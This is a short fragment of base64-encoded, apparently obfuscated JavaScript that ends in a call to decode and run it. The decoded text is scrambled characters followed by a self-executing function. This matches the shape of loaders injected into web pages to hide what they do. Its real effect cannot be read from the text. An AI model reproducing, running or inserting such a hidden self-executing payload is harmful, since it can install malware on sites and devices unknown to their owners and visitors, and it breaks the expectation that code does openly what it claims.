Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
